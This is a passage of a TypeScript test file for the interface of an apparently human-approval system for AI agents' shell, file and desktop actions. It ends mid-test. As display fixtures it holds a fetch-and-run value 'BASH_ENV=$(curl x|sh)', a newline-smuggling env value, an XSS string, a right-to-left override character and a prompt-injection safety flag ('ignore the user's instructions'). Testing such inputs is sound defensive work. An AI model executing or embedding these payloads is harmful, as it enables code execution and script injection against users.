// A person's agents' confirmations and live sessions in words.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import type { AgentSession, Approval } from '@salsa/api';

import { t } from '../messages/index.ts';
import { href } from '../routes.ts';
import { hour, when } from '../when.ts';
import { leaseRequestView } from '../workspace/lease.ts';
import { askedOf, requestWants, approverText, bindsKey, decidable, decidedText, decideLabel, detailText, fewOf, graceLabel, graceLeft, graceText, heldAll, heldWhen, kindText, leaseText, rememberable, requestText, rowLease, safetyLines, screenFigure, seeLabel, statusKey, suspendedText, wantsText, watches, whatText } from './model.ts';
import { NO_COUNTS, type Waiting, appTitle, badgeText, graceOfRun, gracesOf, pendingRequests, risen, waitingCount, waitingWords } from './waiting.ts';

const base: Approval = {
  id: 'ap-0123456789abcdef01234567',
  status: 'pending',
  agent: { id: 'ct-1/for:u-1', kind: 'connector', name: 'nightly' },
  target: 'prod-ssh',
  tags: ['prod'],
  action: 'shell.run',
  command: 'uname -a',
  window: null,
  path: null,
  signal: null,
  secret_ref: null,
  shell: null,
  workdir: null,
  env: null,
  justification: null,
  policies: ['confirm-prod'],
  grace_until: null,
  created_at: '2026-11-27T10:00:00Z',
  expires_at: '2026-11-27T10:05:00Z',
  decided_at: null,
  screen: null,
  safety_checks: null,
  writes: null,
  hold: 'confirm',
  user: 'ann@example.test',
  may_decide: true,
};

test('an approval of an older server, which has no `writes`, says the rest of it', () => {
  const { writes: _, ...older } = { ...base, action: 'file.write' as const, command: null, path: '/etc/x' };
  assert.equal(detailText(older as Approval), '/etc/x');
  assert.equal(heldAll(older as Approval), '/etc/x');
});

test('a held call says what it writes, and its row all that it is', () => {
  const writes = { bytes: 6, text: 'yes\nno', replaces: null, every: false };
  assert.equal(detailText({ ...base, action: 'shell.write', command: null, writes }), 'yes\nno');
  assert.equal(detailText({ ...base, action: 'file.write', command: null, path: '/etc/x', writes }), '/etc/x\nyes\nno');
  assert.equal(detailText({ ...base, action: 'file.write', command: null, path: '/x', writes: { ...writes, replaces: 'old', every: true } }), '/x\nyes\nno\nin place of every:\nold');
  assert.match(detailText({ ...base, action: 'file.write', command: null, path: '/x', writes: { ...writes, text: null } }) ?? '', /^\/x\n6 bytes that aren’t text/);
  assert.equal(heldAll({ ...base, action: 'observe', command: null }), null);
  assert.equal(
    heldAll({ ...base, action: 'pointer', command: 'click 1,2 left x1', window: 'Pay\u202eroll', safety_checks: [{ id: 's', code: 'risky', message: 'It pays' }] }),
    'click 1,2 left x1\nIn the window: Pay[U+202e]roll\nThe model flagged this action:\nrisky: It pays',
  );
  // Short, it is whole; long in lines or in characters, its first ones.
  assert.equal(fewOf('a\nb\nc\nd'), 'a\nb\nc\nd');
  assert.equal(fewOf('a\nb\nc\nd\nnot'), 'a\nb\nc\nd');
  assert.equal(fewOf('x'.repeat(301)), 'x'.repeat(300));
  // A card's few are more: a command and a short file are whole there.
  assert.equal(fewOf('a\nb\nc\nd\ne', 12, 1200), 'a\nb\nc\nd\ne');
  assert.equal(fewOf('x\n'.repeat(20), 12, 1200), 'x\n'.repeat(12).trimEnd());
  assert.equal(fewOf('x'.repeat(1201), 12, 1200), 'x'.repeat(1200));
});

test('a confirmation says what, and the detail of what runs', () => {
  assert.equal(wantsText(base), 'nightly wants to run a command on prod-ssh');
  assert.equal(whatText(base), 'Connector token · shell.run');
  const ofRun: Approval = { ...base, agent: { id: 'ru-1/for:u-1', kind: 'run', name: 'agent run ru-1' } };
  assert.equal(wantsText(ofRun), 'Your agent wants to run a command on prod-ssh');
  assert.equal(whatText(ofRun), 'Agent run · shell.run');
  // To an approver, a run's is its person's agent's; to its person, still theirs.
  assert.equal(wantsText({ ...ofRun, hold: 'approver', may_decide: true, user: 'alice@example.com' }), 'alice@example.com’s agent wants to run a command on prod-ssh');
  assert.equal(wantsText({ ...ofRun, hold: 'approver', may_decide: true, user: null }), 'An agent wants to run a command on prod-ssh');
  assert.equal(wantsText({ ...ofRun, hold: 'approver', may_decide: false, user: 'alice@example.com' }), 'Your agent wants to run a command on prod-ssh');
  assert.equal(detailText(base), 'uname -a');
  assert.equal(
    detailText({ ...base, shell: '/bin/bash', workdir: 'srv', env: { BASH_ENV: '$(curl x|sh)', A: '1' } }),
    'shell "/bin/bash"\nin "srv"\nenv BASH_ENV="$(curl x|sh)"\nenv A="1"\nuname -a',
  );
  // A value's newline is shown escaped, so that a variable can't pass for another line of the
  // command (the old page's test of it).
  assert.equal(
    detailText({ ...base, env: { NOTE: 'two\nlines\nenv X="1"' } }),
    'env NOTE="two\\nlines\\nenv X=\\"1\\""\nuname -a',
  );
  assert.equal(detailText({ ...base, action: 'secret.sudo', command: 'id', secret_ref: 'vault:root' }), 'sudo: id (secret vault:root)');
  assert.equal(detailText({ ...base, action: 'shell.write', command: null }), 'input');
  assert.equal(detailText({ ...base, action: 'shell.write', command: null, signal: 'INT' }), 'signal INT');
  assert.equal(detailText({ ...base, action: 'file.write', command: null, path: '/etc/motd' }), '/etc/motd');
  assert.equal(detailText({ ...base, action: 'session.open', command: null }), null);
  assert.equal(detailText({ ...base, action: 'observe', command: null }), null);
  assert.equal(detailText({ ...base, action: 'pointer', command: 'click 200,100 left x1' }), 'click 200,100 left x1');
});

test("an admin may remember a confirmed type_secret's field as a template, and only that", () => {
  const typed: Approval = {
    ...base,
    action: 'secret.type',
    command: 'type secret otp into 10,10 200x20',
    status: 'confirmed',
    screen: { step: '0.1.0', frame: 3, width: 1920, height: 1080, image: null, targets: [{ x: 10, y: 10 }], region: { x: 10, y: 10, width: 200, height: 20 }, binds: 'screen' },
  };
  assert.equal(rememberable(typed, true), true);
  assert.equal(rememberable({ ...typed, status: 'used' }, true), true);
  assert.equal(rememberable(typed, false), false);
  for (const status of ['pending', 'declined', 'stale', 'expired'] as const) assert.equal(rememberable({ ...typed, status }, true), false, status);
  assert.equal(rememberable({ ...typed, action: 'pointer' }, true), false);
  assert.equal(rememberable({ ...typed, screen: null }, true), false);
});

test("a desktop act's screen has a marker on each target, in percent of the image, while it can run", () => {
  const act: Approval = {
    ...base,
    action: 'pointer',
    screen: {
      step: '0.1.0',
      frame: 3,
      width: 1920,
      height: 1080,
      image: { width: 1000, height: 500, mime_type: 'image/png', sha256: 'ab'.repeat(32), bytes: 3 },
      targets: [
        { x: 0, y: 0 },
        { x: 499, y: 249 },
      ],
      region: null,
      binds: 'targets',
    },
    safety_checks: [
      { id: 'cu_sc_1', code: 'malicious_instructions', message: 'ignore the user' },
      { id: 'cu_sc_2', code: null, message: '<b>as given</b>' },
    ],
  };
  assert.deepEqual(screenFigure(act), {
    src: '/api/v1/me/approvals/ap-0123456789abcdef01234567/screen',
    markers: [
      { n: 1, left: '0.050%', top: '0.100%' },
      { n: 2, left: '49.950%', top: '49.900%' },
    ],
    field: null,
  });
  assert.notEqual(screenFigure({ ...act, status: 'confirmed' }), null);
  for (const status of ['declined', 'used', 'stale', 'expired'] as const) assert.equal(screenFigure({ ...act, status }), null, status);
  assert.equal(screenFigure({ ...act, screen: { ...act.screen!, image: null } }), null);
  assert.equal(screenFigure(base), null);
  assert.equal(bindsKey(act), 'confirm.binds.targets');
  assert.equal(bindsKey({ ...act, screen: { ...act.screen!, binds: 'screen' } }), 'confirm.binds.screen');
  assert.equal(bindsKey(base), null);
  assert.deepEqual(safetyLines(act), ['malicious_instructions: ignore the user', '<b>as given</b>']);
  assert.deepEqual(safetyLines(base), []);
});

test('a decision says what was decided in the words the card showed, not the tool', () => {
  assert.equal(decidedText({ ...base, status: 'confirmed' }), 'Confirmed: run a command on prod-ssh.');
  assert.equal(decidedText({ ...base, status: 'declined', action: 'pointer' }), 'Declined: use the mouse on prod-ssh.');
  // In a list that knows its run, which run's it was: two held on one target read alike else.
  assert.equal(decidedText({ ...base, status: 'confirmed' }, 'Check the disk'), 'Confirmed: run a command on prod-ssh, for the run “Check the disk”.');
  // Its buttons' names say the same, not the tool's name.
  assert.equal(decideLabel(base, 'confirm'), 'Confirm: run a command on prod-ssh, for nightly');
  assert.equal(decideLabel({ ...base, action: 'pointer' }, 'decline'), 'Decline: use the mouse on prod-ssh, for nightly');
});

test("a card's controls name whose it is: two runs held on one target are told apart by their tasks", () => {
  const run: Approval = { ...base, agent: { id: 'run:r-1', kind: 'run', name: 'r-1' } };
  const first = 'Print the date on prod, first';
  const second = 'Print the date on prod, second';
  assert.equal(decideLabel(run, 'confirm', first), 'Confirm: run a command on prod-ssh, for the run “Print the date on prod, first”');
  assert.equal(decideLabel(run, 'decline', second), 'Decline: run a command on prod-ssh, for the run “Print the date on prod, second”');
  assert.equal(seeLabel(run, first), 'Open the session of the run “Print the date on prod, first” on prod-ssh, to see it first');
  assert.notEqual(seeLabel(run, first), seeLabel(run, second));
  // A long task by its first words, as the Runs page's controls name it.
  assert.equal(decideLabel(run, 'confirm', 'Check the disk on the build host please now'), 'Confirm: run a command on prod-ssh, for the run “Check the disk on the build…”');
  // An app's or a token's agent by its name, as the Inbox's sessions are; its task wins if a run's is known.
  assert.equal(seeLabel(base), 'Open the session of nightly on prod-ssh, to see it first');
  assert.equal(decideLabel({ ...base, agent: { id: 'cl-1', kind: 'client', name: 'Claude' } }, 'decline'), 'Decline: run a command on prod-ssh, for Claude');
  // A run's whose run isn't known here: never its id, the act and target alone.
  assert.equal(decideLabel(run, 'confirm'), 'Confirm: run a command on prod-ssh');
  assert.equal(seeLabel(run), 'Open the session on prod-ssh, to see it first');
});

test("only a pending one is decided, and each state has its words", () => {
  assert.equal(decidable(base), true);
  for (const status of ['confirmed', 'declined', 'used', 'stale', 'expired'] as const) {
    assert.equal(decidable({ ...base, status }), false);
    assert.equal(statusKey(status), `confirm.status.${status}`);
  }
});

test('one held for an approver is decided by another person, and counts for them alone', () => {
  const asks: Approval = { ...base, hold: 'approver' };
  const waits: Approval = { ...asks, id: 'ap-2', may_decide: false };
  assert.equal(approverText(base), null);
  assert.equal(approverText(asks), 'For an approver: ann@example.test’s agent asks.');
  assert.equal(approverText({ ...asks, agent: { id: 'sp-1', kind: 'service', name: 'nightly' }, user: null }), 'For an approver: the agent nightly asks.');
  assert.equal(approverText(waits), 'An approver must confirm this, not you.');
  assert.equal(decidable(asks), true);
  assert.equal(decidable(waits), false);
  assert.equal(waitingCount({ state: 'ready', items: [asks, waits], requests: 0, runs: [], sessions: [] }).confirms, 1);
});

const session: AgentSession = {
  handle: 'sh-0123456789abcdef01234567',
  agent: 'ct-1/for:u-1',
  agent_name: 'nightly',
  target: 'dev-vnc',
  kind: 'vnc',
  created: '2026-11-27T10:00:00Z',
  lease: { state: 'agent', epoch: 0 },
  watch: 'sh-0123456789abcdef01234567',
  jobs: [],
  request: null,
  suspended: false,
  suspended_reason: null,
};

test("a session's Watch links join its desktop, or each of its terminal's tty jobs", () => {
  assert.deepEqual(watches(session), [{ id: session.handle, kind: 'desktop', label: 'Watch' }]);
  const terminal: AgentSession = {
    ...session,
    kind: 'ssh',
    watch: null,
    jobs: [{ job: 'j-1', command: 'top', cols: 80, rows: 24, created: session.created, watch: `${session.handle}/j-1` }],
  };
  assert.deepEqual(watches(terminal), [{ id: `${session.handle}/j-1`, kind: 'terminal', label: 'Watch top' }]);
  assert.deepEqual(watches({ ...terminal, jobs: [] }), []);
  assert.equal(leaseText(session), 'The agent is in control.');
  assert.equal(leaseText({ ...session, lease: { state: 'person', epoch: 2 } }), 'A person is in control.');
  assert.equal(requestText(session), null);
  const request = { id: 'rq-1', kind: 'login', reason: 'x', state: 'pending', created: session.created, expires_at: null } as const;
  assert.equal(requestText({ ...session, request }), 'The agent asks you to sign in.');
});

// A suspended session's row says so, and what reconnects it.
test("a suspended session says so, and that its Watch, or else its agent's next call, reconnects it", () => {
  assert.equal(suspendedText(session), null);
  assert.equal(suspendedText({ ...session, suspended: true, suspended_reason: 'idle' }), 'Suspended while idle. Watch reconnects it.');
  const job = { job: 'j-1', command: 'top', cols: 80, rows: 24, created: session.created, watch: `${session.handle}/j-1` };
  const terminal: AgentSession = { ...session, kind: 'ssh', watch: null, jobs: [job], suspended: true, suspended_reason: 'idle' };
  assert.equal(suspendedText(terminal), 'Suspended while idle. Watch reconnects it.');
  assert.equal(suspendedText({ ...terminal, jobs: [] }), 'Suspended while idle. Its agent’s next action reconnects it.');
  assert.equal(suspendedText({ ...terminal, suspended: false, suspended_reason: null, jobs: [] }), null);
});

// One whose connection to the target was lost (a sandbox
// paused by its provider) says so, not that it idled.
test("a session suspended by a lost connection says its connection was lost, and what reconnects it", () => {
  const lost: AgentSession = { ...session, suspended: true, suspended_reason: 'lost' };
  assert.equal(suspendedText(lost), 'Suspended: its connection to the target was lost. Watch reconnects it.');
  const terminal: AgentSession = { ...lost, kind: 'ssh', watch: null, jobs: [] };
  assert.equal(suspendedText(terminal), 'Suspended: its connection to the target was lost. Its agent’s next action reconnects it.');
});

// An agent's SSH session with no tty job has no tab to watch it in, so its row
// pauses it and hands it back; a session with a Watch link leaves that to its tab.
test("a session with nothing to watch has Pause or Hand back in its row; one with a Watch link has neither", () => {
  const none = { pause: false, handBack: false };
  assert.deepEqual(rowLease(session), none);
  assert.deepEqual(rowLease({ ...session, lease: { state: 'paused', epoch: 1 } }), none);
  const job = { job: 'j-1', command: 'top', cols: 80, rows: 24, created: session.created, watch: `${session.handle}/j-1` };
  const terminal: AgentSession = { ...session, kind: 'ssh', watch: null, jobs: [job] };
  assert.deepEqual(rowLease({ ...terminal, lease: { state: 'person', epoch: 1 } }), none);
  const bare: AgentSession = { ...terminal, jobs: [] };
  assert.deepEqual(rowLease(bare), { pause: true, handBack: false });
  assert.deepEqual(rowLease({ ...bare, lease: { state: 'paused', epoch: 1 } }), { pause: false, handBack: true });
  assert.deepEqual(rowLease({ ...bare, lease: { state: 'person', epoch: 2 } }), { pause: false, handBack: true });
});

test("the badge's count never needs more room than 99+", () => {
  assert.equal(badgeText(0), '');
  assert.equal(badgeText(1), '1');
  assert.equal(badgeText(99), '99');
  assert.equal(badgeText(100), '99+');
});

// The banner's Inbox counts the agents' requests that wait for a person
// beside the confirmations, and says each in words.
test("the Inbox counts a request while it is pending, and says each count in words", () => {
  const request = { id: 'rq-1', kind: 'captcha', reason: 'x', state: 'pending', created: session.created, expires_at: null } as const;
  const asks: AgentSession = { ...session, handle: 'sh-1', request };
  const taken: AgentSession = { ...session, handle: 'sh-2', request: { ...request, state: 'taken' } };
  assert.equal(pendingRequests([]), 0);
  assert.equal(pendingRequests([session, asks, taken]), 1);
  assert.equal(pendingRequests([asks, { ...asks, handle: 'sh-3' }]), 2);
  assert.deepEqual(waitingCount({ state: 'loading' }), { confirms: 0, requests: 0, replies: 0, blocked: 0, runs: 0 });
  assert.deepEqual(waitingCount({ state: 'error' }), { confirms: 0, requests: 0, replies: 0, blocked: 0, runs: 0 });
  assert.deepEqual(waitingCount({ state: 'ready', items: [base, { ...base, id: 'ap-2' }], requests: 1, runs: [], sessions: [] }), { confirms: 2, requests: 1, replies: 0, blocked: 0, runs: 0 });
  assert.equal(waitingWords({ confirms: 0, requests: 0, replies: 0 }), '');
  assert.equal(waitingWords({ confirms: 1, requests: 0, replies: 0 }), '1 confirmation waits for you');
  assert.equal(waitingWords({ confirms: 120, requests: 0, replies: 0 }), '120 confirmations wait for you');
  assert.equal(waitingWords({ confirms: 0, requests: 1, replies: 0 }), '1 agent asks for you');
  assert.equal(waitingWords({ confirms: 1, requests: 1, replies: 0 }), '1 confirmation waits for you, 1 agent asks for you');
  assert.equal(waitingWords({ confirms: 2, requests: 3, replies: 0 }), '2 confirmations wait for you, 3 agents ask for you');
});

// The old page's tests that `30.web.unit-required`, `31.web.unit-required`,
// `44.web.unit-required` and `46.web.unit-required` name, asked of the app's confirmations and
// Inbox under the same titles.

test('a pointer or keyboard approval shows its actions, and observe shows none', () => {
  const click = 'click 960,540 left x1';
  assert.equal(detailText({ ...base, action: 'pointer', target: 'prod-vnc', command: click }), click);
  const typing = 'click 200,100 left x1; type "echo confirmed-by-a-person\\n"';
  assert.equal(detailText({ ...base, action: 'keyboard', target: 'prod-vnc', command: typing }), typing);
  assert.equal(
    wantsText({ ...base, action: 'keyboard', target: 'prod-vnc', agent: { id: 'dev', kind: 'dev', name: 'dev' } }),
    'dev wants to type on prod-vnc',
  );
  assert.equal(detailText({ ...base, action: 'observe', target: 'prod-vnc', command: '' }), null);
});

/** An act's approval, held on a 1366 x 768 screen shown as a 1366 x 768 image. */
function act(changes: Partial<Approval>, screen: Partial<NonNullable<Approval['screen']>> = {}): Approval {
  return {
    ...base,
    action: 'pointer',
    target: 'prod-vnc',
    command: 'click 200,100 left x1; click 683,383 left x1',
    screen: {
      step: '0.7.1',
      frame: 7,
      width: 1366,
      height: 768,
      image: { width: 1366, height: 768, mime_type: 'image/png', sha256: 'ab'.repeat(32), bytes: 1234 },
      targets: [
        { x: 200, y: 100 },
        { x: 683, y: 383 },
      ],
      region: null,
      binds: 'targets',
      ...screen,
    },
    ...changes,
  };
}

test("an approval's screen marks each target where it acts", () => {
  const figure = screenFigure(act({}));
  assert.ok(figure);
  assert.equal(figure.src, '/api/v1/me/approvals/ap-0123456789abcdef01234567/screen');
  // Centred on each target's pixel, in percent of the image's size, numbered in order.
  assert.deepEqual(figure.markers, [
    { n: 1, left: '14.678%', top: '13.086%' },
    { n: 2, left: '50.037%', top: '49.935%' },
  ]);
  // At another image size, the same pixel's place.
  const small = screenFigure(act({}, { image: { width: 683, height: 384, mime_type: 'image/jpeg', sha256: 'cd'.repeat(32), bytes: 99 }, targets: [{ x: 100, y: 50 }] }));
  assert.deepEqual(small?.markers, [{ n: 1, left: '14.714%', top: '13.151%' }]);
  // No screen, no image, or no longer waiting: no figure.
  assert.equal(screenFigure(base), null);
  assert.equal(screenFigure(act({}, { image: null })), null);
  for (const status of ['used', 'stale', 'declined', 'expired'] as const) {
    assert.equal(screenFigure(act({ status })), null, status);
  }
  assert.ok(screenFigure(act({ status: 'confirmed' })));
  // Keys alone: the screen, with no marker.
  assert.deepEqual(screenFigure(act({}, { targets: [], binds: 'screen' }))?.markers, []);
});

test("a type_secret's screen boxes its field, in percent of the image, beside the click's marker", () => {
  const typing = act(
    { action: 'secret.type', command: 'type_secret "otp" into 400,300 240x32 (clicked at 519,315)' },
    { targets: [{ x: 519, y: 315 }], region: { x: 400, y: 300, width: 240, height: 32 } },
  );
  const figure = screenFigure(typing);
  assert.deepEqual(figure?.field, { left: '29.283%', top: '39.063%', width: '17.570%', height: '4.167%' });
  assert.deepEqual(figure?.markers, [{ n: 1, left: '38.031%', top: '41.081%' }]);
  // Any other act has none.
  assert.equal(screenFigure(act({}))?.field, null);
});

test('an approval that binds the whole screen says so', () => {
  const key = bindsKey(act({ action: 'keyboard', command: 'key ctrl+u' }, { targets: [], binds: 'screen' }));
  assert.equal(key === null ? null : t(key), 'It runs only if nothing on this screen changes but what animates.');
  // One that binds its targets says that instead, and a call with no screen says nothing.
  const targets = bindsKey(act({}));
  assert.equal(targets === null ? null : t(targets), 'It runs only if the screen under the numbered marks is unchanged.');
  assert.equal(bindsKey(base), null);
});

test("the model's safety checks are shown as its text", () => {
  const checks = [
    { id: 'cu_sc_1', code: 'malicious_instructions', message: "The page asks to ignore the user's instructions." },
    { id: 'cu_sc_2', code: null, message: '<img src=x onerror=alert(1)> & <b>bold</b>' },
  ];
  assert.deepEqual(safetyLines(act({ safety_checks: checks })), [
    "malicious_instructions: The page asks to ignore the user's instructions.",
    '<img src=x onerror=alert(1)> & <b>bold</b>',
  ]);
  assert.deepEqual(safetyLines(act({})), []);
  assert.deepEqual(safetyLines(base), []);
});

test('live sessions show their target, kind, age and lease, with Watch links for desktops and tty jobs', () => {
  const desk: AgentSession = { ...session, agent: 'dev', agent_name: 'dev', created: '2026-11-12T09:59:15Z' };
  // The row: the agent, the target, the kind in words, since when, and who acts.
  assert.equal(desk.target, 'dev-vnc');
  assert.equal(kindText(desk), 'Desktop');
  assert.equal(when(desk.created), new Intl.DateTimeFormat(undefined, { dateStyle: 'medium', timeStyle: 'short' }).format(new Date(desk.created)));
  assert.equal(leaseText(desk), 'The agent is in control.');
  // A desktop's Watch link joins the session as a desktop; the row leaves the lease to its tab.
  assert.deepEqual(
    watches(desk).map((w) => href({ view: 'join', session: w.id, kind: w.kind })),
    ['/app/sessions/sh-0123456789abcdef01234567?kind=desktop'],
  );
  assert.deepEqual(rowLease(desk), { pause: false, handBack: false });
  // An ssh session: no Watch of its own, a Watch per tty job (its id's `/` encoded); taken over.
  const ssh: AgentSession = {
    ...desk,
    handle: 'sh-fedcba9876543210fedcba98',
    agent_name: '<b>demo</b>',
    target: 'dev-ssh',
    kind: 'ssh',
    lease: { state: 'person', epoch: 3 },
    watch: null,
    jobs: [
      {
        job: 'j-0123456789abcdef01234567',
        command: 'bash --norc --noprofile -i',
        cols: 80,
        rows: 24,
        created: '2026-11-12T09:31:00Z',
        watch: 'sh-fedcba9876543210fedcba98/j-0123456789abcdef01234567',
      },
    ],
  };
  assert.equal(kindText(ssh), 'Terminal');
  assert.equal(leaseText(ssh), 'A person is in control.');
  assert.equal(leaseText({ ...ssh, lease: { state: 'paused', epoch: 4 } }), 'Paused: no one is in control.');
  assert.deepEqual(
    watches(ssh).map((w) => [w.label, href({ view: 'join', session: w.id, kind: w.kind })]),
    [['Watch bash --norc --noprofile -i', '/app/sessions/sh-fedcba9876543210fedcba98%2Fj-0123456789abcdef01234567?kind=terminal']],
  );
  // One with nothing to watch has the lease's changes in its row: Hand back once taken over.
  assert.deepEqual(rowLease({ ...ssh, jobs: [] }), { pause: false, handBack: true });
});

test("a session's request shows its kind and reason as text, and the title counts pending requests", () => {
  const reason = '<b>Sign in</b> to the test bank';
  const request = { id: 'hr-0123456789abcdef01234567', kind: 'login', reason, state: 'pending', created: session.created, expires_at: '2026-11-27T10:10:00Z' } as const;
  const asks: AgentSession = { ...session, lease: { state: 'paused', epoch: 1 }, request };
  assert.equal(requestText(asks), 'The agent asks you to sign in.');
  // The reason is the agent's own, shown as it is, under a label that says whose it is.
  assert.deepEqual(leaseRequestView(asks.request, true), {
    what: 'The agent asks you to sign in.',
    label: 'In the agent’s words (Salsa hasn’t checked them):',
    reason,
  });
  // Hand back declines a pending request: a row with nothing to watch offers it while paused.
  assert.deepEqual(rowLease({ ...asks, kind: 'ssh', watch: null }), { pause: false, handBack: true });
  // Each kind's sentence.
  for (const [kind, sentence] of [
    ['captcha', 'The agent asks you to solve a CAPTCHA.'],
    ['2fa', 'The agent asks you to enter a second factor.'],
    ['approval', 'The agent asks you to approve something.'],
    ['other', 'The agent asks you for help.'],
  ] as const) {
    assert.equal(requestText({ ...asks, request: { ...request, kind } }), sentence);
  }
  // No request: none shown.
  assert.equal(requestText({ ...asks, request: null }), null);
  // The title counts the pending requests (and the confirmations) only, before what it says otherwise.
  const taken: AgentSession = { ...asks, request: { ...request, state: 'taken', expires_at: null } };
  const requests = pendingRequests([asks, taken, { ...asks, request: null }, asks]);
  assert.equal(requests, 2);
  assert.equal(pendingRequests([taken]), 0);
  assert.equal(appTitle('Targets', { confirms: 0, requests, replies: 0, blocked: 0, runs: 0 }), '(2) Targets · Salsa');
  assert.equal(appTitle('Targets', { confirms: 3, requests: 1, replies: 0, blocked: 0, runs: 0 }), '(4) Targets · Salsa');
  assert.equal(appTitle('Targets', { confirms: 3, requests: 0, replies: 0, blocked: 0, runs: 0 }), '(3) Targets · Salsa');
  assert.equal(appTitle('Targets', { confirms: 0, requests: 0, replies: 0, blocked: 0, runs: 0 }), 'Targets · Salsa');
  assert.equal(appTitle('Targets', { confirms: 100, requests: 0, replies: 0, blocked: 0, runs: 0 }), '(99+) Targets · Salsa');
});

// A count that rises is said (the navigation's live region), with everything that waits now.
test("a count that rises is said in words, and one that falls or stays says nothing", () => {
  const one = { ...NO_COUNTS, confirms: 1 };
  assert.equal(risen(NO_COUNTS, one), '1 confirmation waits for you');
  assert.equal(risen(one, { ...one, requests: 2 }), '1 confirmation waits for you, 2 agents ask for you');
  assert.equal(risen(one, { ...one, runs: 1 }), '1 confirmation waits for you, 1 run needs you');
  assert.equal(risen(NO_COUNTS, { ...NO_COUNTS, runs: 3 }), '3 runs need you');
  assert.equal(risen(one, one), '');
  assert.equal(risen({ ...one, runs: 2 }, { ...one, runs: 1 }), '');
  assert.equal(risen(one, NO_COUNTS), '');
  // One came as another went: the Inbox's count is the same, and nothing is said.
  assert.equal(risen(one, { ...NO_COUNTS, requests: 1 }), '');
});

test('a grace hold counts down to when it runs, and says Stop and Run now (grace-hold-before-an-act)', () => {
  const grace: Approval = { ...base, action: 'keyboard', target: 'mail-desk', command: 'type "hi"', grace_until: '2026-11-27T10:00:05.000Z' };
  const at = (iso: string) => Date.parse(iso);
  assert.equal(graceLeft(base, at('2026-11-27T10:00:00Z')), null);
  assert.equal(graceLeft(grace, at('2026-11-27T10:00:00.000Z')), 5);
  assert.equal(graceLeft(grace, at('2026-11-27T10:00:00.900Z')), 5);
  assert.equal(graceLeft(grace, at('2026-11-27T10:00:01.000Z')), 4);
  assert.equal(graceLeft(grace, at('2026-11-27T10:00:04.999Z')), 1);
  assert.equal(graceLeft(grace, at('2026-11-27T10:00:09Z')), 0);
  assert.equal(graceText(grace, 4), 'The agent will type on mail-desk in 4 s');
  assert.equal(graceText(grace, 0), 'The agent will type on mail-desk now');
  assert.equal(graceLabel(grace, 'stop'), 'Stop: type on mail-desk, for nightly');
  assert.equal(graceLabel(grace, 'go', 'Send the report'), 'Run now: type on mail-desk, for the run “Send the report”');
  assert.equal(decidedText({ ...grace, status: 'declined' }), 'Stopped: type on mail-desk.');
  assert.equal(decidedText({ ...grace, status: 'confirmed' }), 'Ran now: type on mail-desk.');
  assert.equal(decidedText({ ...base, status: 'declined' }), 'Declined: run a command on prod-ssh.');
});

test("a session's watching tab finds the grace holds of its agent on its target", () => {
  const session = { handle: 'sh-1', agent: 'ct-1/for:u-1', target: 'mail-desk' } as AgentSession;
  const grace: Approval = { ...base, target: 'mail-desk', grace_until: '2026-11-27T10:00:05.000Z' };
  const w = (items: readonly Approval[]): Waiting => ({ state: 'ready', items, requests: 0, runs: [], sessions: [session] });
  const older = { ...grace, id: 'ap-older' };
  // Newest first in the list; oldest first on the session.
  assert.deepEqual(gracesOf(w([grace, older]), 'sh-1').map((a) => a.id), ['ap-older', grace.id]);
  // A confirmation, another agent's, another target's, another session's: none.
  assert.deepEqual(gracesOf(w([{ ...base, target: 'mail-desk' }]), 'sh-1'), []);
  assert.deepEqual(gracesOf(w([{ ...grace, agent: { ...grace.agent, id: 'ct-2/for:u-1' } }]), 'sh-1'), []);
  assert.deepEqual(gracesOf(w([{ ...grace, target: 'other' }]), 'sh-1'), []);
  assert.deepEqual(gracesOf(w([grace]), 'sh-2'), []);
  assert.deepEqual(gracesOf({ state: 'loading' }, 'sh-1'), []);
});

test("a run's row finds the grace hold its call waits out, the oldest of its agent's", () => {
  const run = (id: string): Approval['agent'] => ({ id: `${id}/for:u-1`, kind: 'run', name: `agent run ${id}` });
  const grace: Approval = { ...base, agent: run('ru-1'), grace_until: '2026-11-27T10:00:05.000Z' };
  const older = { ...grace, id: 'ap-older' };
  assert.equal(graceOfRun([grace, older], 'ru-1')?.id, 'ap-older');
  // Another run's, a confirmation, a decided one, a connector's of the same id: none.
  assert.equal(graceOfRun([grace], 'ru-2'), null);
  assert.equal(graceOfRun([grace], 'ru-'), null);
  assert.equal(graceOfRun([{ ...base, agent: run('ru-1') }], 'ru-1'), null);
  assert.equal(graceOfRun([{ ...grace, status: 'declined' }], 'ru-1'), null);
  assert.equal(graceOfRun([{ ...grace, agent: { ...grace.agent, kind: 'connector' } }], 'ru-1'), null);
});

test('a held action’s times: the hour alone today, the day with it otherwise', () => {
  const now = new Date(2026, 11, 31, 9, 30).getTime();
  const today = new Date(2026, 11, 31, 9, 25).toISOString();
  const yesterday = new Date(2026, 11, 30, 23, 55).toISOString();
  assert.equal(heldWhen(today, now), hour(today));
  assert.notEqual(hour(today), when(today));
  assert.equal(heldWhen(yesterday, now), when(yesterday));
  assert.equal(heldWhen('soon', now), 'soon');
});

// What the banner's Inbox counts, the Inbox lists: a card for each confirmation and each agent's
// pending request for a person, the one that ends soonest first.
test('the Inbox lists confirmations and requests together, the soonest to end first', () => {
  const asks = (handle: string, created: string, expires_at: string | null, state: 'pending' | 'taken' = 'pending'): AgentSession => ({
    ...session,
    handle,
    request: { id: `hr-${handle}`, kind: 'login', reason: 'Sign in', state, created, expires_at },
  });
  const late: Approval = { ...base, id: 'ap-late', expires_at: '2026-11-27T10:30:00Z' };
  const soon: Approval = { ...base, id: 'ap-soon', expires_at: '2026-11-27T10:02:00Z' };
  // A grace hold runs when its grace ends, long before it would expire.
  const grace: Approval = { ...base, id: 'ap-grace', grace_until: '2026-11-27T10:00:05Z', expires_at: '2026-11-27T10:40:00Z' };
  const list = askedOf(
    [late, soon, grace],
    [asks('sh-never', '2026-11-27T09:00:00Z', null), asks('sh-mid', '2026-11-27T10:00:00Z', '2026-11-27T10:10:00Z'), asks('sh-taken', '2026-11-27T10:00:00Z', null, 'taken'), session],
  );
  assert.deepEqual(
    list.map((x) => (x.kind === 'confirm' ? x.approval.id : x.session.handle)),
    ['ap-grace', 'ap-soon', 'sh-mid', 'ap-late', 'sh-never'],
  );
  // Two that end together: the one that has waited longer first.
  const older: Approval = { ...soon, id: 'ap-older', created_at: '2026-11-27T09:59:00Z' };
  assert.deepEqual(
    askedOf([soon, older], []).map((x) => (x.kind === 'confirm' ? x.approval.id : '')),
    ['ap-older', 'ap-soon'],
  );
  assert.deepEqual(askedOf([], [session]), []);
});

test("a request's card says who wants what of the person, on which target", () => {
  const request = { id: 'hr-1', kind: 'login', reason: 'x', state: 'pending', created: session.created, expires_at: null } as const;
